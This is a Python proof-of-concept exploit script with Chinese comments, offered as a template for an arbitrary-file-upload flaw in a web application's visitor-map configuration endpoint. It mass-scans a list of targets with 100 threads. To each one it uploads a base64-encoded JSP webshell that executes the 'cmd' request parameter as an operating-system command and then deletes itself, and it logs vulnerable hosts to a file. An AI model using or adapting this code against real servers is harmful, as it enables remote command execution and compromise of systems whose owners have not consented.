# poc 模板的写法
import argparse,sys,requests,json
import urllib3
import warnings
from multiprocessing.dummy import Pool # 多线程的库

# 禁用不安全请求警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def main():
    # sqlmap 都需要通过命令行传递参数
    # 单个url和一个文件
    # 初始化
    parse = argparse.ArgumentParser(description="任意文件上传")

    # 添加命令行参数
    parse.add_argument('-u','--url',dest='url',type=str,help='please input your link')
    parse.add_argument('-f','--file',dest='file',type=str,help='please input your file')

    # 实例化
    args = parse.parse_args()

    # 对用户输入的参数做判断 输入正确 url file 输入错误弹出提示
    if args.url and not args.file:
        poc(args.url)
    elif args.file and not args.url:
        # 多线程处理
        url_list = [] # 用于接收读取文件之后的url
        with open(args.file,'r',encoding='utf-8') as fp:
            for url in fp.readlines():
                url_list.append(url.strip())
        mp = Pool(100)
        mp.map(poc,url_list)
        mp.close
        mp.join
        
    else:
        print(f"Usage python {sys.argv[0]} -h")

def poc(target):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36 Edg/141.0.0.0",
        "Content-Type": "application/json",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"
    }
    link = "/manage/visitorMapConfig/updateVisitorMapConfig.do?recoToken=SGUsqvF7cVS"
    data={
        "id": 1,
        "mapName": "test",
        "fileType": "jz.jsp",
        "updatedPhoto": "PCUgamF2YS5pby5JbnB1dFN0cmVhbSBpbiA9IFJ1bnRpbWUuZ2V0UnVudGltZSgpLmV4ZWMocmVxdWVzdC5nZXRQYXJhbWV0ZXIoImNtZCIpKS5nZXRJbnB1dFN0cmVhbSgpO2ludCBhID0gLTE7Ynl0ZVtdIGIgPSBuZXcgYnl0ZVsyMDQ4XTtvdXQucHJpbnQoIjxwcmU+Iik7d2hpbGUoKGE9aW4ucmVhZChiKSkhPS0xKXtvdXQucHJpbnRsbihuZXcgU3RyaW5nKGIsMCxhKSk7fW91dC5wcmludCgiPC9wcmU+Iik7bmV3IGphdmEuaW8uRmlsZShhcHBsaWNhdGlvbi5nZXRSZWFsUGF0aChyZXF1ZXN0LmdldFNlcnZsZXRQYXRoKCkpKS5kZWxldGUoKTslPg=="
        }
    try:
        res1 = requests.get(url=target,headers=headers,verify=False,timeout=10)
        if res1.status_code == 200:
            print(res1.status_code)
            res2 = requests.post(url=target+link,headers=headers,json=data,verify=False,timeout=10)
            print(res2.text)
            res2_content = res2.text
            print(res2_content)
            if "更新成功" in res2_content:
                print(f"[+]该{target}任意文件上传")
                # 写入到一个文件中
                with open('result2.txt','a',encoding='utf-8') as f:
                    f.write(f"[+++]该{target}任意文件上传"+"\n")
            else:
                print(f"[---]该{target}不任意文件上传")
    except:
        print(f"该{target}存在问题，请手工测试")
# 函数入口

if __name__ == "__main__":
    main()
